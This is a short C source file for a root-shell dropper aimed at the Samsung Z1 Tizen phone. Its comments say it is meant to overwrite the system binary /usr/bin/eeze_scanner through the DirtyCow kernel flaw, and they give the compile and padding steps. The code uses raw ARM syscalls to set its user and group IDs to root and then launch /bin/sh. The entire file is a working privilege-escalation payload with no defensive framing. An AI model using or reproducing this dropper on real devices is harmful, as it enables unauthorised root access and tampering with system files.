/*
 * drop.c - SUID root dropper for Samsung Z1 Tizen
 *
 * Replaces /usr/bin/eeze_scanner via DirtyCow.
 * When executed (as SUID root), drops to root shell.
 *
 * Compile:
 *   arm-linux-gnueabi-gcc -nostdlib -static -std=c99 -Os -o drop drop.c
 *   pad to 12480 bytes (size of /usr/bin/eeze_scanner)
 */

/* Direct ARM Linux syscall wrapper.
 * ARM EABI: r7=syscall_number, r0-r5=args, svc #0 to invoke.
 */
static inline long syscall6(long n, long a1, long a2, long a3,
                             long a4, long a5, long a6) {
    register long r7 __asm__("r7") = n;
    register long r0 __asm__("r0") = a1;
    register long r1 __asm__("r1") = a2;
    register long r2 __asm__("r2") = a3;
    register long r3 __asm__("r3") = a4;
    register long r4 __asm__("r4") = a5;
    register long r5 __asm__("r5") = a6;
    __asm__ __volatile__(
        "svc #0"
        : "+r"(r0)
        : "r"(r1), "r"(r2), "r"(r3), "r"(r4), "r"(r5), "r"(r7)
        : "memory");
    return r0;
}

/* Entry point (no libc, no crt0).
 * _start is the ELF entry when -nostdlib is used.
 */
void _start(void) {
    /* setuid(0) - ARM syscall 23 */
    syscall6(23, 0, 0, 0, 0, 0, 0);

    /* setgid(0) - ARM syscall 47 */
    syscall6(47, 0, 0, 0, 0, 0, 0);

    /* execve("/bin/sh", {"/bin/sh", NULL}, NULL) - ARM syscall 11 */
    char *argv[] = {"/bin/sh", 0};
    syscall6(11, (long)"/bin/sh", (long)argv, 0, 0, 0, 0);

    /* If execve fails, exit(1) - ARM syscall 1 */
    syscall6(1, 1, 0, 0, 0, 0, 0);
}
